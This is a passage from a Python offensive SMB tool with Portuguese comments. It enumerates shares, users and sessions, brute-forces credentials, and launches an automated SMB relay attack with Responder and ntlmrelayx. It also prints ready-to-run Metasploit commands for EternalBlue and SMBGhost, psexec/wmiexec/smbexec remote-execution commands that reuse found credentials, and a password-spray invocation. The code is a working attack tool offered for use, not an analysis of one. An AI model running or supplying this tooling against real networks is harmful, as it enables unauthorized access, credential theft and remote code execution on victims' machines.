                pass   # outros erros, silencioso
    if not found:
        print(f"  {R}[-] Nenhum share acessivel por nome direto{W}")
    return found


def format_size(size):
    for unit in ["B", "KB", "MB", "GB"]:
        if size < 1024:
            return f"{size:.1f} {unit}"
        size /= 1024
    return f"{size:.1f} TB"


def list_files(conn, share_name, path="\\", depth=0, max_depth=2):
    if depth > max_depth:
        return
    indent = "    " * (depth + 1)
    try:
        files = conn.listPath(share_name, path + "*")
        for f in files:
            fname = f.get_longname()
            if fname in (".", ".."):
                continue
            if f.is_directory():
                print(f"{indent}{C}[D] {fname}/{W}")
                list_files(conn, share_name, path + fname + "\\",
                           depth + 1, max_depth)
            else:
                size_str = format_size(f.get_filesize())
                print(f"{indent}{G}[F] {fname:<40}{W} {Y}{size_str}{W}")
    except Exception as e:
        err = str(e)
        if "STATUS_ACCESS_DENIED" in err:
            print(f"{indent}{R}[!] Acesso negado{W}")
        elif "STATUS_NO_SUCH_FILE" not in err and \
             "STATUS_OBJECT_NAME_NOT_FOUND" not in err:
            print(f"{indent}{R}[!] {err[:80]}{W}")


def explore_shares(conn, shares_info, max_depth=2):
    skip = {"IPC$", "print$"}
    accessible = []
    for name, tipo, remark in shares_info:
        if name in skip or tipo in ("IPC", "Impressora"):
            continue
        print(f"\n{B}[*] Explorando: \\\\<host>\\{name}{W}")
        try:
            conn.listPath(name, "\\*")
            print(f"  {G}[+] Acessivel!{W}")
            accessible.append(name)
            list_files(conn, name, "\\", 0, max_depth)
        except Exception as e:
            err = str(e)
            if "STATUS_ACCESS_DENIED" in err:
                print(f"  {R}[-] Acesso negado{W}")
            else:
                print(f"  {Y}[-] {err[:80]}{W}")
    return accessible


# ─── Auto-enumeracao com ferramentas externas ────────────────────────────────

def run_crackmapexec(ip, user="", passwd=""):
    """Roda crackmapexec com varias opcoes e exibe resultados."""
    print(f"\n{B}[*] Rodando crackmapexec...{W}")
    cme_opts = [
        ("--shares",    "Shares"),
        ("--users",     "Usuarios"),
        ("--sessions",  "Sessoes"),
        ("--rid-brute", "RID Brute (usuarios)"),
    ]
    base_cmd = ["crackmapexec", "smb", ip, "-u", user, "-p", passwd]
    for flag, desc in cme_opts:
        print(f"\n  {C}[cme] {desc}:{W}")
        try:
            result = subprocess.run(
                base_cmd + [flag],
                capture_output=True, text=True, timeout=30
            )
            for line in result.stdout.splitlines():
                line = line.strip()
                if not line:
                    continue
                if "Pwn3d!" in line or "[+]" in line:
                    print(f"    {G}{line}{W}")
                elif "[-]" in line or "Error" in line.lower():
                    print(f"    {R}{line}{W}")
                else:
                    print(f"    {C}{line}{W}")
        except subprocess.TimeoutExpired:
            print(f"    {Y}[!] Timeout{W}")
        except FileNotFoundError:
            print(f"    {Y}[!] crackmapexec nao encontrado{W}")
            break
        except Exception as e:
            print(f"    {Y}[!] Erro: {e}{W}")


def run_smbmap(ip, user="", passwd=""):
    """Roda smbmap para listar shares e permissoes."""
    print(f"\n{B}[*] Rodando smbmap...{W}")
    try:
        cmd = ["smbmap", "-H", ip, "-u", user or "''", "-p", passwd or "''"]
        result = subprocess.run(cmd, capture_output=True, text=True, timeout=20)
        output = result.stdout + result.stderr
        for line in output.splitlines():
            line = line.strip()
            if not line or "SMBMap" in line or "---" in line:
                continue
            if "READ" in line or "WRITE" in line:
                print(f"  {G}{line}{W}")
            elif "no access" in line.lower() or "denied" in line.lower():
                print(f"  {R}{line}{W}")
            elif line:
                print(f"  {C}{line}{W}")
    except FileNotFoundError:
        print(f"  {Y}[!] smbmap nao encontrado{W}")
    except Exception as e:
        print(f"  {Y}[!] Erro smbmap: {e}{W}")


def run_enum4linux(ip):
    """Roda enum4linux-ng e extrai informacoes relevantes."""
    print(f"\n{B}[*] Rodando enum4linux-ng...{W}")
    try:
        result = subprocess.run(
            ["enum4linux-ng", "-A", ip],
            capture_output=True, text=True, timeout=120
        )
        output = result.stdout
        # Filtra as linhas mais uteis
        capture = False
        for line in output.splitlines():
            stripped = line.strip()
            # Secoes relevantes
            if any(k in stripped for k in ["[+]", "[!]", "NetBIOS", "OS:", "OS version",
                                            "OS build", "FQDN", "SMB signing",
                                            "user:", "group:", "Supported dialects",
                                            "SMB 1.0", "SMB 2", "SMB 3"]):
                if "[+]" in stripped:
                    print(f"  {G}{stripped}{W}")
                elif "[!]" in stripped:
                    print(f"  {Y}{stripped}{W}")
                else:
                    print(f"  {C}    {stripped}{W}")
    except subprocess.TimeoutExpired:
        print(f"  {Y}[!] enum4linux-ng timeout (120s){W}")
    except FileNotFoundError:
        print(f"  {Y}[!] enum4linux-ng nao encontrado{W}")
    except Exception as e:
        print(f"  {Y}[!] Erro: {e}{W}")


def launch_relay_attack(ip, iface="eth0"):
    """
    Lanca ataque SMB Relay em janelas tmux separadas.
    Requer tmux instalado. Cria sessao 'smb_relay' com dois panes:
      - Pane 0: Responder (captura hashes)
      - Pane 1: ntlmrelayx (relay para o alvo)
    """
    print(f"\n{B}[*] Lancando ataque SMB Relay via tmux...{W}")

    # Verifica dependencias
    for tool in ["tmux", "responder", "impacket-ntlmrelayx"]:
        if subprocess.run(["which", tool],
                          capture_output=True).returncode != 0:
            print(f"  {R}[!] '{tool}' nao encontrado. Instale antes de continuar.{W}")
            return False

    session = "smb_relay"

    # Mata sessao anterior se existir
    subprocess.run(["tmux", "kill-session", "-t", session],
                   capture_output=True)

    try:
        # Cria nova sessao tmux com Responder no pane 0
        subprocess.run([
            "tmux", "new-session", "-d", "-s", session,
            "-x", "220", "-y", "50"
        ], check=True)

        # Pane 0: Responder (captura hashes NTLM)
        responder_cmd = f"echo '[RESPONDER] Iniciando captura de hashes...' && responder -I {iface} -rdwv"
        subprocess.run([
            "tmux", "send-keys", "-t", f"{session}:0.0",
            responder_cmd, "Enter"
        ], check=True)

        # Divide a janela horizontalmente
        subprocess.run([
            "tmux", "split-window", "-v", "-t", f"{session}:0"
        ], check=True)

        # Pane 1: ntlmrelayx (relay para o alvo)
        relay_cmd = (f"echo '[NTLMRELAYX] Aguardando hashes para relay...' && "
                     f"sleep 2 && "
                     f"impacket-ntlmrelayx -t smb://{ip} -smb2support -i")
        subprocess.run([
            "tmux", "send-keys", "-t", f"{session}:0.1",
            relay_cmd, "Enter"
        ], check=True)

        print(f"  {G}[+] Sessao tmux '{session}' criada com sucesso!{W}")
        print(f"  {C}    Pane superior: Responder (capturando hashes){W}")
        print(f"  {C}    Pane inferior: ntlmrelayx (relay para {ip}){W}")
        print(f"\n  {Y}  Para visualizar: tmux attach -t {session}{W}")
        print(f"  {Y}  Para encerrar:   tmux kill-session -t {session}{W}")

        # Abre a sessao tmux automaticamente se em terminal interativo
        if sys.stdout.isatty():
            inp = input(f"\n  {B}Abrir sessao tmux agora? [S/n]: {W}").strip().lower()
            if inp in ("", "s", "y"):
                subprocess.run(["tmux", "attach", "-t", session])

        return True

    except subprocess.CalledProcessError as e:
        print(f"  {R}[!] Erro ao criar sessao tmux: {e}{W}")
        return False
    except Exception as e:
        print(f"  {R}[!] Erro: {e}{W}")
        return False


# ─── Sugestoes pos-exploracao ─────────────────────────────────────────────────

def print_next_steps(ip, creds_found, ms17_vuln, ghost_vuln, relay_vuln, info=None):
    print(f"\n{BOLD}{B}  Proximos passos sugeridos:{W}")
    user, passwd = creds_found if creds_found else ("", "")
    cred_str = f"-U '{user}%{passwd}'" if user else "-U '%'"

    # EOL OS + SMB1 = alta probabilidade de EternalBlue mesmo sem confirmacao
    eol_builds = {"2600","3790","6000","6001","6002","7600","7601","9200","9600"}
    build = (info or {}).get("build", "")
    is_eol = build in eol_builds
    if is_eol and ms17_vuln is None:
        print(f"  {R}{BOLD}[!!!] OS EOL detectado + SMB1 provavelmente ativo = ALTA CHANCE DE MS17-010!{W}")
        print(f"  {Y}      Confirmar com: nmap -p445 --script smb-vuln-ms17-010 {ip}{W}")
        print(f"  {Y}      Se confirmado:{W}")
        print(f"        msfconsole -q -x \"use exploit/windows/smb/ms17_010_eternalblue; set RHOSTS {ip}; set LHOST <seu_ip>; run\"")

    if ms17_vuln:
        print(f"  {R}[!!!] EternalBlue confirmado:{W}")
        print(f"        msfconsole -q -x \"use exploit/windows/smb/ms17_010_eternalblue; set RHOSTS {ip}; set LHOST <seu_ip>; run\"")

    if ghost_vuln:
        print(f"\n  {R}[!!!] SMBGhost (CVE-2020-0796) - SMBv3 RCE:{W}")
        print(f"        # Confirmar vulnerabilidade:")
        print(f"        nmap -p445 --script smb-vuln-cve-2020-0796 {ip}")
        print(f"        # Explorar com Metasploit:")
        print(f"        msfconsole -q -x \"use exploit/windows/smb/cve_2020_0796_smbghost; set RHOSTS {ip}; set LHOST <seu_ip>; run\"")

    if relay_vuln:
        print(f"\n  {R}[!!!] SMB Relay - capture e retransmita hashes NTLM:{W}")
        print(f"        # Terminal 1 - capture hashes:")
        print(f"        responder -I eth0 -rdwv")
        print(f"        # Terminal 2 - relay para o alvo:")
        print(f"        impacket-ntlmrelayx -t smb://{ip} -smb2support -i")

    if creds_found:
        print(f"\n  {G}[+] Com as credenciais encontradas:{W}")
        print(f"        smbclient //{ip}/SHARE {cred_str}")
        print(f"        impacket-psexec '{user}:{passwd}@{ip}'")
        print(f"        impacket-smbexec '{user}:{passwd}@{ip}'")
        print(f"        impacket-wmiexec '{user}:{passwd}@{ip}'")

    # crackmapexec usa -u/-p minusculo
    cme_u = f"-u '{user}'" if user else "-u ''"
    cme_p = f"-p '{passwd}'" if user else "-p ''"
    cme_cred = f"{cme_u} {cme_p}"

    print(f"\n  {C}[*] Enumerar mais:{W}")
    print(f"        crackmapexec smb {ip} {cme_cred} --shares")
    print(f"        crackmapexec smb {ip} {cme_cred} --users")
    print(f"        crackmapexec smb {ip} {cme_cred} --sessions")
    print(f"        crackmapexec smb {ip} {cme_cred} --rid-brute")
    print(f"        enum4linux-ng -A {ip}")
    smbmap_cred = f"-u '{user}' -p '{passwd}'" if user else "-u '' -p ''"
    print(f"        smbmap -H {ip} {smbmap_cred}")
    print(f"\n  {C}[*] Spray de senhas com wordlist:{W}")
    print(f"        python3 smb_scanner.py {ip} --userlist users.txt --passlist passwords.txt --no-vuln")


# ─── Resumo ───────────────────────────────────────────────────────────────────

def print_summary(ip, open_ports, info, anon_conn, brute_conn,
                  accessible_shares, ms17_vuln, ghost_vuln, relay_vuln):
    print(f"\n{BOLD}{Y}{'='*62}{W}")
    print(f"{BOLD}{Y}  RESUMO - {ip}{W}")
    print(f"{BOLD}{Y}{'='*62}{W}")
    print(f"  Portas abertas:      {G}{open_ports}{W}")
    if info.get("host"):
        print(f"  Hostname:            {C}{info['host']}{W}")
    eol_builds = {"2600","3790","6000","6001","6002","7600","7601","9200","9600"}
    if info.get("build"):
        build = info["build"]
        os_name = WIN_BUILDS.get(build, f"Windows build {build}")
        eol = build in eol_builds
        color = R if eol else C
        eol_tag = f" {BOLD}[EOL - SEM SUPORTE]{W}" if eol else ""
        print(f"  Sistema Operacional: {color}{os_name}{eol_tag}{W}")
    elif info.get("os"):
        print(f"  Sistema Operacional: {C}{info['os']}{W}")
    if info.get("dialect"):
        print(f"  Protocolo SMB:       {C}{info.get('dialect')}{W}")

    # MS17-010
    if ms17_vuln is True:
        ms17_str = f"{R}{BOLD}VULNERAVEL!{W}"
    elif ms17_vuln is False:
        ms17_str = f"{G}Nao vulneravel{W}"
    else:
        ms17_str = f"{Y}Inconclusivo{W}"
    print(f"  MS17-010 (EBlue):    {ms17_str}")

    # CVE-2020-0796 SMBGhost
    if ghost_vuln is True:
        ghost_str = f"{R}{BOLD}VULNERAVEL! CVE-2020-0796{W}"
    elif ghost_vuln is False:
        ghost_str = f"{G}Nao detectado{W}"
    else:
        ghost_str = f"{Y}Inconclusivo{W}"
    print(f"  SMBGhost (CVE-0796): {ghost_str}")

    # SMB Relay
    relay_str = f"{R}{BOLD}POSSIVEL (signing desabilitado){W}" if relay_vuln else f"{G}Bloqueado (signing ativo){W}"
    print(f"  SMB Relay:           {relay_str}")

    print(f"  Acesso anonimo:      "
          + (f"{G}SIM{W}" if anon_conn else f"{R}NAO{W}"))
    print(f"  Brute force:         "
          + (f"{R}{BOLD}CREDENCIAL ENCONTRADA{W}" if brute_conn else f"{G}Nenhuma{W}"))
    print(f"  Shares acessiveis:   "
          + (f"{G}{accessible_shares}{W}" if accessible_shares
             else f"{R}Nenhum{W}"))
    print(f"{BOLD}{Y}{'='*62}{W}\n")


# ─── Main ─────────────────────────────────────────────────────────────────────

def main():
    parser = argparse.ArgumentParser(
        description="SMB Scanner v2.2 - Descoberta e teste de vulnerabilidades SMB"
    )
    parser.add_argument("ip",            help="IP alvo")
    parser.add_argument("--no-vuln",     action="store_true",
                        help="Pula verificacao de vulnerabilidades")
    parser.add_argument("--no-brute",    action="store_true",
                        help="Pula brute force de credenciais")
    parser.add_argument("--depth",       type=int, default=2,
                        help="Profundidade de listagem de arquivos (padrao: 2)")
    parser.add_argument("--user",        help="Usuario para login direto")
    parser.add_argument("--password",    help="Senha para login direto")
    parser.add_argument("--userlist",    help="Arquivo com lista de usuarios (um por linha)")
    parser.add_argument("--passlist",    help="Arquivo com lista de senhas (uma por linha)")
    # Novas opcoes de automacao
    parser.add_argument("--auto-enum",   action="store_true",
                        help="Roda crackmapexec + smbmap + enum4linux-ng automaticamente")
    parser.add_argument("--relay",       action="store_true",
                        help="Lanca ataque SMB Relay via tmux (Responder + ntlmrelayx)")
    parser.add_argument("--iface",       default="eth0",
                        help="Interface de rede para o Responder (padrao: eth0)")
    args = parser.parse_args()

    ip = args.ip
    banner()
    print(f"{BOLD}  Alvo: {C}{ip}{W}  |  {Y}{datetime.now().strftime('%Y-%m-%d %H:%M:%S')}{W}\n")

    # 1. Portas
    open_ports = check_smb_ports(ip)
    if not open_ports:
        print(f"\n{R}[!] Nenhuma porta SMB aberta. Encerrando.{W}\n")
        sys.exit(0)

    # 2. Info + signing
    info = get_smb_info(ip)
    signing_required = info.get("signing_required", False)

    # 3. NetBIOS
    netbios_query(ip)

    # 4. Vulnerabilidades
    ms17_vuln  = None
    ghost_vuln = None
    relay_vuln = False
    if not args.no_vuln:
        ms17_vuln = check_ms17_010_impacket(ip)
        if ms17_vuln is None:
            ms17_vuln = check_ms17_010_nmap(ip)
        ghost_vuln = check_smbghost(ip)
        relay_vuln = check_smb_relay(ip, signing_required)
        check_smb_vulns_nmap(ip)

    # 5. Acesso anonimo
    anon_conn, anon_user, anon_pass = try_anonymous_login(ip)

    # 6. Login com credencial fornecida
    manual_conn = None
    if args.user:
        print(f"\n{B}[*] Tentando login com credenciais fornecidas...{W}")
        try:
            manual_conn = SMBConnection(ip, ip, timeout=5)
            manual_conn.login(args.user, args.password or "")
            print(f"  {G}[+] Login OK: {args.user}:{args.password or ''}{W}")
        except Exception as e:
            print(f"  {R}[-] Falhou: {e}{W}")
            manual_conn = None

    # 7. Enumeracao RPC
    enum_users_rpc(ip,
                   anon_user or args.user or "",
                   anon_pass or args.password or "")

    # 8. Brute force (somente se sem acesso)
    brute_conn = brute_user = brute_pass = None
    if not args.no_brute and not anon_conn and not manual_conn:
        userlist  = load_wordlist(args.userlist)  if args.userlist  else None
        passlist  = load_wordlist(args.passlist)  if args.passlist  else None
        brute_conn, brute_user, brute_pass = brute_force(ip, userlist, passlist)

    # Usa a melhor conexao disponivel
    active_conn = manual_conn or anon_conn or brute_conn
    active_user = args.user or anon_user or brute_user or ""
    active_pass = args.password or anon_pass or brute_pass or ""

    accessible_shares = []
    if active_conn:
        shares_info = list_shares(active_conn, ip)
        if shares_info:
            accessible_shares = explore_shares(active_conn, shares_info,
                                               max_depth=args.depth)
        active_conn.close()
    else:
        print(f"\n{R}[!] Sem acesso autenticado. Use --user/--password ou --userlist/--passlist.{W}")

    # 9. Resumo + proximos passos
    creds = (active_user, active_pass) if active_conn else None
    print_summary(ip, open_ports, info, anon_conn, brute_conn,
                  accessible_shares, ms17_vuln, ghost_vuln, relay_vuln)
    print_next_steps(ip, creds, ms17_vuln, ghost_vuln, relay_vuln, info=info)

    # 10. Auto-enumeracao (--auto-enum)
    if args.auto_enum:
        print(f"\n{BOLD}{B}{'='*62}{W}")
        print(f"{BOLD}{B}  AUTO-ENUM{W}")
        print(f"{BOLD}{B}{'='*62}{W}")
        run_crackmapexec(ip, active_user, active_pass)
        run_smbmap(ip, active_user, active_pass)
        run_enum4linux(ip)

    # 11. SMB Relay (--relay)
    if args.relay:
        if relay_vuln:
            launch_relay_attack(ip, iface=args.iface)
        else:
            print(f"\n{Y}[!] SMB Relay nao aplicavel (signing obrigatorio no alvo){W}")


if __name__ == "__main__":
    main()
